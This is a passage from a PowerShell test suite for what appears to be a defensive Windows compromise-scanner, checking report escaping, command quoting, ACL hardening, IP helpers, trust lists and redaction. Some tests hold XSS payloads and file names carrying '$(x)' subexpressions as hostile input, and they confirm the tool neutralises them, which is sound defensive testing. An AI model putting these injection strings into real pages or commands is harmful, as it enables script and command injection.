    $childB = [PSCustomObject]@{ ProcessId = 21; ParentProcessId = 11; Name = "powershell.exe"; CreationDate = $t0 }
    $lookup = @{ 10 = $realParent; 11 = $reused }
    Assert-True ((Get-ParentProcess -Process $childA -Lookup $lookup).ProcessId -eq 10 -and $null -eq (Get-ParentProcess -Process $childB -Lookup $lookup)) "A process that started after the child is not treated as its parent (PID reuse)"

    Write-TestHeader "Module Error Category"
    $moduleCats = @{}
    foreach ($m in Get-ChildItem "$repoRoot\modules" -Filter "Check-*.ps1") {
        $mName = $m.BaseName -replace '^Check-', ''
        $cats = @([regex]::Matches((Get-Content $m.FullName -Raw), '-Category "(\w+)"') | ForEach-Object { $_.Groups[1].Value } | Sort-Object -Unique)
        $moduleCats[$mName] = $cats
    }
    $catWrong = @($moduleCats.Keys | Where-Object { $moduleCats[$_].Count -gt 0 -and (Get-ModuleCategory $_) -notin $moduleCats[$_] })
    Assert-True ($catWrong.Count -eq 0) "Module errors use the same category as the module's findings" ($catWrong -join ", ")

    Write-TestHeader "Function Names"
    # The orchestrator, lib\ and every module share one scope: a name defined in two files would silently replace the other
    $fnFiles = @{}
    foreach ($codeFile in @(Get-Item "$repoRoot\AmIHacked.ps1") + @(Get-ChildItem "$repoRoot\lib", "$repoRoot\modules" -Filter "*.ps1")) {
        $fnAst = [System.Management.Automation.Language.Parser]::ParseFile($codeFile.FullName, [ref]$null, [ref]$null)
        foreach ($fn in $fnAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true)) {
            if (-not $fnFiles.ContainsKey($fn.Name)) { $fnFiles[$fn.Name] = [System.Collections.Generic.List[string]]::new() }
            if (-not $fnFiles[$fn.Name].Contains($codeFile.Name)) { $fnFiles[$fn.Name].Add($codeFile.Name) }
        }
    }
    $fnShared = @($fnFiles.Keys | Where-Object { $fnFiles[$_].Count -gt 1 } | ForEach-Object { "$_ ($($fnFiles[$_] -join ', '))" })
    Assert-True ($fnFiles.Count -ge 100 -and $fnShared.Count -eq 0) "No function name is defined in more than one script file" ($fnShared -join "; ")
    $conflictModule = Join-Path $testTempDir "Check-Conflict.ps1"
    Set-Content -LiteralPath $conflictModule -Value "function Write-Status { }`nfunction Test-AihUniqueHelperName { }`nfunction Invoke-ConflictChecks { }" -Encoding UTF8
    $conflicts = @(Get-ModuleFunctionConflict -Path $conflictModule)
    Assert-True ($conflicts.Count -eq 1 -and $conflicts[0] -eq "Write-Status") "A module that redefines a loaded function is detected before it is loaded" ($conflicts -join ", ")

    Write-TestHeader "Harness Isolation"
    # Scans started by this harness must not read the developer's config\config.json
    $harnessAst = [System.Management.Automation.Language.Parser]::ParseFile($PSCommandPath, [ref]$null, [ref]$null)
    # A scan is "& <path>\AmIHacked.ps1 ..." or "<powershell> -File <path>\AmIHacked.ps1 ..."
    $scanCalls = @($harnessAst.FindAll({ param($n)
        if ($n -isnot [System.Management.Automation.Language.CommandAst]) { return $false }
        $els = @($n.CommandElements)
        if ($n.InvocationOperator -eq "Ampersand" -and $els[0].Extent.Text -match 'AmIHacked\.ps1["'']$') { return $true }
        for ($i = 0; $i -lt $els.Count - 1; $i++) {
            if ($els[$i] -is [System.Management.Automation.Language.CommandParameterAst] -and $els[$i].ParameterName -eq "File" -and $els[$i + 1].Extent.Text -match 'AmIHacked\.ps1["'']$') { return $true }
        }
        return $false
    }, $true))
    $noConfig = @($scanCalls | Where-Object { @($_.CommandElements | Where-Object { $_ -is [System.Management.Automation.Language.CommandParameterAst] -and $_.ParameterName -eq "ConfigPath" }).Count -eq 0 } | ForEach-Object { "line $($_.Extent.StartLineNumber)" })
    $noConfig += @(Select-String -LiteralPath $PSCommandPath -Pattern 'AddScript\(.*AmIHacked\.ps1' | Where-Object { $_.Line -notmatch '-ConfigPath' } | ForEach-Object { "line $($_.LineNumber)" })
    Assert-True ($scanCalls.Count -ge 20 -and $noConfig.Count -eq 0) "Every scan the harness starts passes -ConfigPath" "$($scanCalls.Count) scans; without -ConfigPath: $($noConfig -join ', ')"
    $cfgUsed = Get-Content -LiteralPath $testConfigPath -Raw | ConvertFrom-Json
    Assert-True (@($cfgUsed.Suppressions).Count -eq 0 -and -not $cfgUsed.VirusTotalAPIKey -and -not $cfgUsed.AbuseIPDBKey) "The harness config has no suppressions and no API keys"
    function Get-Date { "leaked mock" }
    function Write-Status { "leaked mock" }
    Reset-TestFunction
    Assert-True ((Get-Command Get-Date).CommandType -eq "Cmdlet" -and (Get-Command Write-Status).ScriptBlock.File -like "*\lib\Helpers.ps1") "A mock of a cmdlet or a helper does not outlive its section"

    Write-TestHeader "Remediation Command Quoting"
    $quoteCases = @("plain.lnk", "it's.lnk", ("typo" + [char]0x2019 + "s.lnk"), ("a" + [char]0x2018 + "b" + [char]0x201B + ".lnk"), "dollar `$(x).lnk")
    $quoteWrong = @(foreach ($q in $quoteCases) {
        $cmd = "Remove-Item -LiteralPath $(ConvertTo-PSLiteral "C:\x\$q")"
        $tok = $null; $err = $null
        $ast = [System.Management.Automation.Language.Parser]::ParseInput($cmd, [ref]$tok, [ref]$err)
        $stmts = @($ast.EndBlock.Statements)
        $arg = if ($stmts.Count -eq 1) { $stmts[0].PipelineElements[0].CommandElements[2].Value } else { $null }
        if (@($err).Count -gt 0 -or $stmts.Count -ne 1 -or $arg -ne "C:\x\$q") { $q }
    })
    Assert-True ($quoteWrong.Count -eq 0) "Values in remediation commands stay one literal argument, whatever quotes they contain" ($quoteWrong -join " | ")
    Assert-True ((ConvertTo-WqlString "a'b\c") -eq "a\'b\\c") "Values in WQL filters are escaped"
    $remLines = @(Get-ChildItem "$repoRoot\modules", "$repoRoot\lib" -Filter "*.ps1" | Select-String -Pattern '-Remediation "[^"]*''\$\(' | ForEach-Object { "$($_.Filename):$($_.LineNumber)" })
    Assert-True ($remLines.Count -eq 0) "Remediation commands build quoted values with ConvertTo-PSLiteral" ($remLines -join ", ")

    Write-TestHeader "Console Text"
    $ctl = "name" + [char]27 + "]0;x" + [char]7 + [char]0x9B + "2K"
    $consoleOut = (@(Write-Status "Value $ctl" 6>&1) | ForEach-Object { "$($_.MessageData)" }) -join ""
    Assert-True ((ConvertTo-ConsoleText $ctl) -eq "name\u001B]0;x\u0007\u009B2K" -and $consoleOut -notmatch "[\x00-\x08\x0B-\x1F\x7F\x80-\x9F]") "Console output shows control characters as \uXXXX instead of sending them to the terminal" $consoleOut

    Write-TestHeader "File Access"
    $aclFile = Join-Path $testTempDir "acl_test.json"
    Write-OutputFile -Path $aclFile -Content "{}"
    $me = [Security.Principal.WindowsIdentity]::GetCurrent().User.Value
    $aclSids = @((Get-Acl -LiteralPath $aclFile).Access | ForEach-Object { $_.IdentityReference.Translate([Security.Principal.SecurityIdentifier]).Value } | Sort-Object -Unique)
    Assert-True ((Get-Acl -LiteralPath $aclFile).AreAccessRulesProtected -and @($aclSids | Where-Object { $_ -notin @($me, "S-1-5-32-544", "S-1-5-18") }).Count -eq 0) "Output files are readable only by the current user, Administrators and SYSTEM" ($aclSids -join ", ")
    # Get-NonAdminWriter lives in AmIHacked.ps1 (it runs before lib\Helpers.ps1 is loaded): load just that function
    $mainAst = [System.Management.Automation.Language.Parser]::ParseFile("$repoRoot\AmIHacked.ps1", [ref]$null, [ref]$null)
    $writerFn = $mainAst.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq "Get-NonAdminWriter" }, $false)
    . ([scriptblock]::Create($writerFn.Extent.Text))
    Assert-True (@(Get-NonAdminWriter $testTempDir).Count -gt 0 -and @(Get-NonAdminWriter (Join-Path $env:SystemRoot "System32\kernel32.dll")).Count -eq 0) "Files a normal user can change are told apart from administrator-only system files"

    Write-TestHeader "Baseline Access After An Elevated Scan"
    $bwFn = $mainAst.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq "Get-BaselineWriter" }, $false)
    . ([scriptblock]::Create($bwFn.Extent.Text))
    # What an elevated scan sets up: the tool folder and reports folder without delete rights for the user, the baseline read-only
    $hRoot = Join-Path $testTempDir "acl_hardened"
    $hDir = Join-Path $hRoot "reports"
    New-Item -ItemType Directory -Path $hDir -Force | Out-Null
    Set-PrivateAcl $hRoot -UserAccess NoDelete
    Set-PrivateAcl $hDir -UserAccess NoDelete
    $hBase = Join-Path $hDir "baseline_latest.json"
    Write-OutputFile -Path $hBase -Content "{}" -UserAccess Read
    $userAces = { param($p) @((Get-Acl -LiteralPath $p).Access | Where-Object { $_.IdentityReference.Translate([Security.Principal.SecurityIdentifier]).Value -eq $me }) }
    $fileBits = 0; foreach ($a in (& $userAces $hBase)) { $fileBits = $fileBits -bor [int64]$a.FileSystemRights }
    $dirAces = @(& $userAces $hDir)
    $dirBits = 0; foreach ($a in @($dirAces | Where-Object { -not ($_.PropagationFlags -band [System.Security.AccessControl.PropagationFlags]::InheritOnly) })) { $dirBits = $dirBits -bor [int64]$a.FileSystemRights }
    Assert-True (($fileBits -band 0xD0006) -eq 0 -and ($fileBits -band 0x1) -ne 0) "A baseline written elevated is read-only for the user's own account" ("0x{0:X}" -f $fileBits)
    Assert-True (($dirBits -band 0xD0040) -eq 0 -and ($dirBits -band 0x2) -ne 0 -and @($dirAces | Where-Object { $_.PropagationFlags -band [System.Security.AccessControl.PropagationFlags]::InheritOnly }).Count -eq 1) "The elevated reports folder lets the user add reports but not delete or rename entries" ("0x{0:X}" -f $dirBits)
    Assert-True (@(Get-BaselineWriter $hBase | Where-Object { $_ -notlike "* (owner)" }).Count -eq 0 -and @(Get-BaselineWriter $aclFile | Where-Object { $_ -notlike "* (owner)" }).Count -gt 0) "A protected baseline is not reported as writable; one in a folder the user can delete from is" ((@(Get-BaselineWriter $hBase) + "|" + @(Get-BaselineWriter $aclFile)) -join ", ")
    $hReport = Join-Path $hDir "AmIHacked_acl.json"
    $reportOk = try { Write-OutputFile -Path $hReport -Content "{}"; Remove-Item -LiteralPath $hReport -Force -ErrorAction Stop; -not (Test-Path -LiteralPath $hReport) } catch { $false }
    Assert-True $reportOk "Reports can still be written and removed in the elevated reports folder"
    if (-not (Test-ProcessElevated)) {
        $editDenied = try { [System.IO.File]::WriteAllText($hBase, "[]"); $false } catch { $true }
        $delDenied = try { Remove-Item -LiteralPath $hBase -Force -ErrorAction Stop; $false } catch { $true }
        $renDenied = try { Rename-Item -LiteralPath $hDir -NewName "reports_moved" -ErrorAction Stop; $false } catch { $true }
        Assert-True ($editDenied -and $delDenied -and $renDenied -and (Test-Path -LiteralPath $hBase)) "Without elevation the user cannot edit, delete or move away that baseline" "edit=$editDenied delete=$delDenied rename=$renDenied"
    } else {
        Write-Host "  [SKIP] Denial of edit/delete/rename is checked in a session without elevation" -ForegroundColor Yellow
    }
    # Give the user's access back and remove the folder. icacls, because Set-Acl (and so Set-PrivateAcl) fails on the
    # read-only baseline without elevation; the owner can always rewrite the DACL this way.
    icacls $hRoot /reset /T /Q | Out-Null
    Remove-Item -LiteralPath $hRoot -Recurse -Force -ErrorAction SilentlyContinue
    Assert-True (-not (Test-Path -LiteralPath $hRoot)) "The hardened test folder can be given back to the user and removed"

    Write-TestHeader "Report Escaping And Copy Commands"
    $escFindings = [System.Collections.ArrayList]::new()
    $escFindings.Add([PSCustomObject]@{ Severity = "WARNING"; Category = "Unit"; Title = "e1"; Description = "a <script>x</script> b"; Remediation = "If unexpected, disable it: Disable-ScheduledTask -TaskName 'T' -TaskPath '\'"; Details = @{ P = '</pre><script>1</script>' }; MITRE = @("T1059.001") }) | Out-Null
    $escFindings.Add([PSCustomObject]@{ Severity = "WARNING"; Category = "Unit"; Title = "e2"; Description = "d"; Remediation = "<img src=x onerror=alert(1)> Run sfc /scannow. Then reboot."; Details = $null; MITRE = @() }) | Out-Null
    $escReport = Join-Path $testTempDir "unit_escape.html"
    Generate-HtmlReport -Findings $escFindings -SystemInfo @{ ComputerName = "U"; UserName = "u"; Domain = "u"; OSVersion = "u"; OSBuild = "0"; PSVersion = "5.1"; IsAdmin = $false; ScanTime = (Get-Date) } `
        -OutputFile $escReport -Duration ([timespan]::FromSeconds(1)) -Version "test" *> $null
    $escHtml = Get-Content $escReport -Raw
    Assert-True ($escHtml -notmatch '<script>x' -and $escHtml -match '&lt;script&gt;x' -and $escHtml -notmatch '<img src=x' -and $escHtml -notmatch '</pre><script>1') "Description, Remediation and Details markup is escaped in the report"
    $copyCmds = @([regex]::Matches($escHtml, '<code class="ps-cmd"[^>]*>([^<]*)</code>') | ForEach-Object { [System.Net.WebUtility]::HtmlDecode($_.Groups[1].Value) })
    Assert-True ($copyCmds -contains "Disable-ScheduledTask -TaskName 'T' -TaskPath '\'" -and $copyCmds -contains "sfc /scannow" -and $copyCmds.Count -eq 2) "Copy commands cover the whole PowerShell command and stop at the sentence end" ($copyCmds -join " | ")
    Assert-True ($escHtml -match 'href=.https://attack\.mitre\.org/techniques/T1059/001/') "MITRE sub-technique IDs link to the technique page"
    $hostile = [PSCustomObject]@{ Severity = "WARNING"; Category = "Unit"; RuleId = "AIH-UNIT-X"; Key = "k<'&`">"; Title = "T <b>'&`""; Description = "D <i>'&`""
        Remediation = "Then remove it: Remove-Item -LiteralPath 'C:\a&b<c>.txt'"; Details = @{ P = "<'&`">" }; MITRE = @("T1059.001") }
    $hostileHtml = ConvertTo-FindingHtml $hostile
    $hostileCmds = @([regex]::Matches($hostileHtml, '<code class="ps-cmd"[^>]*>([^<]*)</code>') | ForEach-Object { [System.Net.WebUtility]::HtmlDecode($_.Groups[1].Value) })
    $hostileAttr = [regex]::Match($hostileHtml, 'data-search="([^"]*)"').Groups[1].Value
    Assert-True ($hostileHtml.Contains("T &lt;b&gt;&#39;&amp;&quot;") -and $hostileHtml.Contains("D &lt;i&gt;&#39;&amp;&quot;") -and $hostileHtml.Contains("key <code>k&lt;&#39;&amp;&quot;&gt;</code>") -and
                 $hostileHtml -notmatch "<[bi]>" -and $hostileHtml -notmatch "<'&") "Title, description, key and details encode <, >, &, double and single quotes"
    Assert-True ($hostileCmds.Count -eq 1 -and $hostileCmds[0] -eq "Remove-Item -LiteralPath 'C:\a&b<c>.txt'") "A copy command with quotes, & and <> is encoded in the page and copies exactly as written" ($hostileCmds -join " | ")
    Assert-True ([System.Net.WebUtility]::HtmlDecode($hostileAttr) -eq "t <b>'&`" aih-unit-x k<'&`"> unit") "The search attribute holds the encoded, lower-cased title, rule, key and category" $hostileAttr
    $quotedCmds = @([regex]::Matches((ConvertTo-RemediationHtml "Check the setting with 'netsh winhttp show proxy'. If you didn't configure it, reset it: netsh winhttp reset proxy"), '<code class="ps-cmd"[^>]*>([^<]*)</code>') | ForEach-Object { [System.Net.WebUtility]::HtmlDecode($_.Groups[1].Value) })
    $quotedCmds += @([regex]::Matches((ConvertTo-RemediationHtml "Run 'sfc /scannow' to restore the legitimate amsi.dll."), '<code class="ps-cmd"[^>]*>([^<]*)</code>') | ForEach-Object { [System.Net.WebUtility]::HtmlDecode($_.Groups[1].Value) })
    Assert-True (($quotedCmds -join "|") -eq "netsh winhttp show proxy|netsh winhttp reset proxy|sfc /scannow") "A quoted system command is copied without its quotes, wherever the sentence ends" ($quotedCmds -join " | ")
    Assert-True ((ConvertTo-RemediationHtml "Run sfc /scannow. Then reg delete `"HKCU\x`" /v A /f") -eq "Run <code class=`"ps-cmd`" onclick=`"copyCmd(this)`">sfc /scannow</code>. Then <code class=`"ps-cmd`" onclick=`"copyCmd(this)`">reg delete &quot;HKCU\x&quot; /v A /f</code>") "System commands are found in the plain remediation text and then encoded"
    $sysReport = Join-Path $testTempDir "unit_sysinfo.html"
    Generate-HtmlReport -Findings ([System.Collections.ArrayList]::new()) -SystemInfo @{ ComputerName = "<zc>"; UserName = "<zu>"; Domain = "<zd>"; OSVersion = "<zo>"; OSBuild = "<zb>1</zb>"; PSVersion = "<zp>"; IsAdmin = $false; ScanTime = (Get-Date) } `
        -OutputFile $sysReport -Duration ([timespan]::FromSeconds(1)) -Version "<zv>" *> $null
    $sysHtml = Get-Content $sysReport -Raw
    Assert-True ($sysHtml -notmatch "<z[cudobpv]>" -and $sysHtml.Contains("&lt;zb&gt;1&lt;/zb&gt;") -and $sysHtml.Contains("v&lt;zv&gt;")) "System information and the version are encoded in the report"
    Assert-True ((Get-ReportStyle) -notmatch '\$[\w({]' -and (Get-ReportScript) -notmatch '\$[\w({]' -and (Get-ReportStyle).Contains("var(--verdict)") -and $sysHtml -match ':root \{ --verdict: #[0-9a-f]{6};') "The report's CSS and script are static; the verdict colour is a CSS custom property"

    Write-TestHeader "Category Names In Report"
    $catFindings = [System.Collections.ArrayList]::new()
    $catFindings.Add([PSCustomObject]@{ Severity = "INFO"; Category = "Process"; Title = "c1"; Description = "d"; Remediation = ""; Details = $null; MITRE = @() }) | Out-Null
    $catFindings.Add([PSCustomObject]@{ Severity = "INFO"; Category = "<b>Custom</b>"; Title = "c2"; Description = "d"; Remediation = ""; Details = $null; MITRE = @() }) | Out-Null
    $catReport = Join-Path $testTempDir "unit_categories.html"
    Generate-HtmlReport -Findings $catFindings -SystemInfo @{ ComputerName = "U"; UserName = "u"; Domain = "u"; OSVersion = "u"; OSBuild = "0"; PSVersion = "5.1"; IsAdmin = $false; ScanTime = (Get-Date) } `
        -OutputFile $catReport -Duration ([timespan]::FromSeconds(1)) -Version "test" *> $null
    $catHtml = Get-Content $catReport -Raw
    Assert-True ($script:CategoryDisplayNames["Process"] -eq "Process & Service Analysis" -and $catHtml -match "Process &amp; Service Analysis" -and $catHtml -notmatch "&amp;amp;" -and $catHtml -notmatch "<b>Custom" -and $catHtml -match "&lt;b&gt;Custom") "Category names are plain text and HTML-encoded once in the report"

    Write-TestHeader "Report Search"
    Assert-True ($catHtml -match 'id="finding-search"' -and $catHtml -match 'function applyFilters' -and $catHtml -match 'data-search="c1 [^"]*process"' -and $catHtml -match 'data-search="c2 [^"]*&lt;b&gt;custom&lt;/b&gt;"') "The report has a search box, and each finding carries escaped, lower-cased search text (title, rule, key, category)"

    Write-TestHeader "SARIF Rule Descriptors"
    $sarifCat = ConvertTo-SarifLog -Findings @(
        [PSCustomObject]@{ Severity = "INFO"; Category = "Process"; Title = "Unsigned/Invalid Process: first.exe"; Description = "d"; RuleId = "AIH-PROC-UNSIGNED"; Key = "a"; MITRE = @() }
        [PSCustomObject]@{ Severity = "CRITICAL"; Category = "Process"; Title = "Unsigned/Invalid Process: second.exe"; Description = "d"; RuleId = "AIH-PROC-UNSIGNED"; Key = "b"; MITRE = @() }
        [PSCustomObject]@{ Severity = "CRITICAL"; Category = "Baseline"; Title = "New Local Account: x"; Description = "d"; RuleId = "AIH-BASE-NEW-ACCOUNT"; Key = "x"; MITRE = @() }
    ) -Version "t"
    $sRules = @($sarifCat.runs[0].tool.driver.rules)
    $unsignedRule = $sRules | Where-Object { $_.id -eq "AIH-PROC-UNSIGNED" }
    $acctRule = $sRules | Where-Object { $_.id -eq "AIH-BASE-NEW-ACCOUNT" }
    Assert-True ($unsignedRule.shortDescription.text -eq "Unsigned/Invalid Process" -and $acctRule.shortDescription.text -eq "New Local Account" -and $acctRule.defaultConfiguration.level -eq "error") "SARIF rule descriptors come from docs/RULES.md (title, and level when the catalogue fixes the severity)" "$($unsignedRule.shortDescription.text) / $($acctRule.shortDescription.text) / $($acctRule.defaultConfiguration.level)"

    Write-TestHeader "Changes Since Last Scan"
    $prevJson = Join-Path $testTempDir "previous_scan.json"
    [System.IO.File]::WriteAllText($prevJson, (@{ Findings = @(
        @{ Severity = "WARNING"; RuleId = "AIH-NET-UNUSUAL-LISTENER"; Key = "6463|Discord"; Title = "Unusual Listening Port: 6463 (Discord)" }
        @{ Severity = "CRITICAL"; RuleId = "AIH-FS-AUTORUN-SUSPICIOUS"; Key = "HKCU:\Run\Old"; Title = "Suspicious Autorun: Old" }
    ) } | ConvertTo-Json -Depth 4), [System.Text.UTF8Encoding]::new($false))
    $curFindings = @(
        [PSCustomObject]@{ Severity = "WARNING"; RuleId = "AIH-NET-UNUSUAL-LISTENER"; Key = "6463|Discord"; Title = "t" }
        [PSCustomObject]@{ Severity = "CRITICAL"; RuleId = "AIH-BASE-NEW-ACCOUNT"; Key = "backdoor"; Title = "t" }
    )
    $chg = Compare-ScanFindings -Findings $curFindings -PreviousJsonPath $prevJson
    Assert-True ($chg.New -eq 1 -and $chg.Unchanged -eq 1 -and @($chg.Resolved).Count -eq 1 -and @($chg.Resolved)[0].Key -eq "HKCU:\Run\Old" -and
                 $curFindings[0].Change -eq "Unchanged" -and $curFindings[1].Change -eq "New") "Findings are marked New or Unchanged against a previous export, and missing ones are Resolved"

    Write-TestHeader "IP Helpers"
    Assert-True ((Test-IPInCIDR "8.8.8.8" "0.0.0.0/0") -and (Test-IPInCIDR "20.1.2.3" "20.0.0.0/8") -and -not (Test-IPInCIDR "21.1.2.3" "20.0.0.0/8")) "Test-IPInCIDR handles /0 and /8"
    Assert-True ((Test-IPInCIDR "1.2.3.4" "1.2.3.4/32") -and -not (Test-IPInCIDR "1.2.3.5" "1.2.3.4/32")) "Test-IPInCIDR handles /32"
    Assert-True ((Test-IPInCIDR "172.20.1.1" "172.16.0.0/12") -and (Test-IPInCIDR "172.31.255.255" "172.16.0.0/12") -and -not (Test-IPInCIDR "172.32.0.1" "172.16.0.0/12") -and -not (Test-IPInCIDR "172.15.255.255" "172.16.0.0/12")) "Test-IPInCIDR handles /12"
    Assert-True ((Test-IPInCIDR "10.1.15.9" "10.1.0.0/20") -and -not (Test-IPInCIDR "10.1.16.0" "10.1.0.0/20")) "Test-IPInCIDR handles /20"
    Assert-True ((Test-IPInCIDR "10.0.0.3" "10.0.0.0/30") -and -not (Test-IPInCIDR "10.0.0.4" "10.0.0.0/30") -and (Test-IPInCIDR "10.0.0.1" "10.0.0.0/31") -and -not (Test-IPInCIDR "10.0.0.2" "10.0.0.0/31")) "Test-IPInCIDR handles /30 and /31"
    Assert-True ((Test-IPInCIDR "2001:db8:abcd::1" "2001:db8:a000::/36") -and -not (Test-IPInCIDR "2001:db8:b000::1" "2001:db8:a000::/36")) "Test-IPInCIDR handles a non-byte-aligned IPv6 prefix"
    Assert-True (-not (Test-IPInCIDR "::ffff:20.1.2.3" "20.0.0.0/8") -and -not (Test-IPInCIDR "20.1.2.3" "2001:db8::/32")) "Test-IPInCIDR does not match across IPv4/IPv6"
    Assert-True ((Test-IsPrivateIP "10.1.2.3") -and (Test-IsPrivateIP "172.16.0.1") -and (Test-IsPrivateIP "192.168.1.1") -and (Test-IsPrivateIP "127.0.0.1") -and (Test-IsPrivateIP "::1") -and (Test-IsPrivateIP "fe80::1")) "Test-IsPrivateIP recognises RFC 1918, loopback and link-local IPv6"
    Assert-True ((Test-IsPrivateIP "169.254.1.1") -and (Test-IsPrivateIP "100.64.0.1") -and (Test-IsPrivateIP "100.127.255.254") -and (Test-IsPrivateIP "fd00::1") -and (Test-IsPrivateIP "FC12:3456::1") -and (Test-IsPrivateIP "::ffff:192.168.1.1") -and (Test-IsPrivateIP "fe80::1%12")) "Test-IsPrivateIP recognises APIPA, CGNAT, IPv6 ULA, mapped and scoped addresses"
    Assert-True (-not (Test-IsPrivateIP "172.32.0.1") -and -not (Test-IsPrivateIP "8.8.8.8") -and -not (Test-IsPrivateIP "100.128.0.1") -and -not (Test-IsPrivateIP "100.63.255.255") -and -not (Test-IsPrivateIP "2001:4860::8888") -and -not (Test-IsPrivateIP "not-an-ip")) "Test-IsPrivateIP rejects public addresses"

    Write-TestHeader "Trust Helpers"
    $savedTrustCfg = $script:Config
    $script:Config = [PSCustomObject]@{ TrustedIPs = @("203.0.113.7", "198.51.100.0/24", "10.0.0.0/"); TrustedCompanies = @("Contoso Ltd"); TrustedDomainSuffixes = @(".contoso.com") }
    $mkSig = { param($status, $subject) [PSCustomObject]@{ Status = $status; SignerCertificate = $(if ($subject) { [PSCustomObject]@{ Subject = $subject } } else { $null }) } }
    Assert-True ((Test-IsTrustedIP "203.0.113.7") -and (Test-IsTrustedIP "198.51.100.42") -and -not (Test-IsTrustedIP "192.0.2.1")) "Test-IsTrustedIP: exact and CIDR entries match, others do not"
    Assert-True (-not (Test-IsTrustedIP "10.0.0.1") -and -not (Test-IPInCIDR "1.2.3.4" "1.2.3.0/") -and -not (Test-IPInCIDR "1.2.3.4" "1.2.3.0/33")) "A malformed CIDR entry (missing or out-of-range prefix) trusts nothing"
    Assert-True ((Test-IsTrustedDomain "cdn.contoso.com") -and (Test-IsTrustedDomain "CDN.CONTOSO.COM") -and -not (Test-IsTrustedDomain "example.org") -and -not (Test-IsTrustedDomain "") -and -not (Test-IsTrustedDomain $null)) "Test-IsTrustedDomain: suffix match is case-insensitive; empty and unrelated names are not trusted"
    Assert-True ((Test-IsTrustedCompany "Contoso Ltd") -and -not (Test-IsTrustedCompany "Fabrikam Inc") -and -not (Test-IsTrustedCompany "") -and -not (Test-IsTrustedCompany $null)) "Test-IsTrustedCompany: listed company trusted; empty and other companies not"
    Assert-True ((Test-IsTrustedSigner (& $mkSig "Valid" "CN=Contoso Ltd, O=Contoso Ltd")) -and -not (Test-IsTrustedSigner (& $mkSig "NotSigned" "CN=Contoso Ltd, O=Contoso Ltd")) -and -not (Test-IsTrustedSigner (& $mkSig "Valid" $null))) "Test-IsTrustedSigner: needs a valid signature with a certificate"
    Assert-True (-not (Test-IsTrustedSigner (& $mkSig "Valid" "CN=Not Contoso Ltd Tools, O=Fan Club")) -and (Test-IsTrustedSigner (& $mkSig "Valid" 'CN=Updater, O="Contoso Ltd"'))) "Test-IsTrustedSigner matches the certificate's CN or O exactly, not a substring"
    $script:Config = [PSCustomObject]@{ TrustedAppDirs = @("Code") }
    Assert-True ((Test-IsInTrustedAppDir (Join-Path $env:LOCALAPPDATA "Code\x.exe")) -and -not (Test-IsInTrustedAppDir "C:\Users\Public\Codex\tool.exe") -and
                 -not (Test-IsInTrustedAppDir (Join-Path $env:TEMP "Code\x.exe"))) "TrustedAppDirs apply only directly under Program Files or AppData, never by substring or inside temp"
    $script:Config = [PSCustomObject]@{ TrustedIPs = @() }
    Assert-True (-not (Test-IsTrustedIP "203.0.113.7")) "Test-IsTrustedIP: an empty list trusts nothing"
    $script:Config = $savedTrustCfg

    Write-TestHeader "Redaction"
    $script:RedactMode = $true
    $script:RedactMap = [ordered]@{ "C:\Users\Jane.Doe" = "C:\Users\REDACTED-USER"; "jdoe" = "REDACTED-USER"; "WS-01" = "REDACTED-PC" }
    Assert-True ((Invoke-Redact "Path C:\Users\Jane.Doe\x on ws-01 by JDOE") -eq "Path C:\Users\REDACTED-USER\x on REDACTED-PC by REDACTED-USER") "Invoke-Redact replaces profile path, host and user case-insensitively"
    $mapBefore = $script:RedactMap
    $rmap = New-RedactMap -UserProfile "C:\Users\Jane.Doe.Contoso" -UserName "jdoe" -MachineName "WS-01" -Domain "CONTOSO" -ShortProfile "C:\Users\JANEDO~1"
    $script:RedactMap = $rmap
    Assert-True ((Invoke-Redact "Temp C:\Users\JANEDO~1\AppData\Local\Temp\x.ps1 and C:\Users\Jane.Doe.Contoso\y") -eq "Temp C:\Users\REDACTED-USER\AppData\Local\Temp\x.ps1 and C:\Users\REDACTED-USER\y") "The 8.3 short form of the profile path is redacted too"
    $verboseRecord = Write-Verbose "Could not read C:\Users\Jane.Doe.Contoso\x on WS-01" -Verbose 4>&1
    Assert-True ("$($verboseRecord.Message)" -eq "Could not read C:\Users\REDACTED-USER\x on REDACTED-PC") "Verbose messages are redacted" "$($verboseRecord.Message)"
    $script:RedactMap = $mapBefore
    $savedMap = $script:RedactMap
    $script:RedactMap = [ordered]@{ "C:\Users\admin" = "C:\Users\REDACTED-USER"; "admin" = "REDACTED-USER" }
    $tokenRed = Invoke-Redact "Run as Administrator: Add-LocalGroupMember -Group 'Administrators' -Member 'admin'. Path C:\Users\admin\x, user admin, C:\Users\admin2"
    Assert-True ($tokenRed -eq "Run as Administrator: Add-LocalGroupMember -Group 'Administrators' -Member 'REDACTED-USER'. Path C:\Users\REDACTED-USER\x, user REDACTED-USER, C:\Users\admin2") "Invoke-Redact replaces whole tokens only (username 'admin' leaves 'Administrators' intact)" $tokenRed
    $script:RedactMap = $savedMap
    $redObj = Invoke-RedactObject @{ A = "jdoe"; B = @("WS-01", "x"); C = [PSCustomObject]@{ D = "C:\Users\Jane.Doe" } }
    Assert-True ($redObj.A -eq "REDACTED-USER" -and $redObj.B[0] -eq "REDACTED-PC" -and $redObj.B[1] -eq "x" -and $redObj.C.D -eq "C:\Users\REDACTED-USER") "Invoke-RedactObject redacts nested hashtables, arrays and objects"
    $when = Get-Date "2026-01-02 03:04:05"
    $redVals = Invoke-RedactObject @{ Ports = @(80, 443); Mixed = @(7, $true, $when, "jdoe"); Pid = 1234; Obj = [PSCustomObject]@{ N = 5; Users = @("jdoe", 3) } }
    $typesOk = ($redVals.Ports[0] -is [int] -and $redVals.Ports[0] -eq 80 -and $redVals.Ports[1] -eq 443 -and
                $redVals.Mixed[0] -eq 7 -and $redVals.Mixed[1] -is [bool] -and $redVals.Mixed[1] -and
                $redVals.Mixed[2] -is [datetime] -and $redVals.Mixed[2] -eq $when -and $redVals.Mixed[3] -eq "REDACTED-USER" -and
                $redVals.Pid -eq 1234 -and $redVals.Obj.N -eq 5 -and $redVals.Obj.Users[0] -eq "REDACTED-USER" -and $redVals.Obj.Users[1] -eq 3)
    Assert-True $typesOk "Invoke-RedactObject keeps numbers, booleans and dates (in arrays and objects) unchanged" ($redVals | ConvertTo-Json -Depth 4 -Compress)
    $redShape = Invoke-RedactObject @{ One = @("jdoe"); Port = @(445); Empty = @(); Nested = @(@(1, 2), 3); Obj = [PSCustomObject]@{ L = @("x") } }
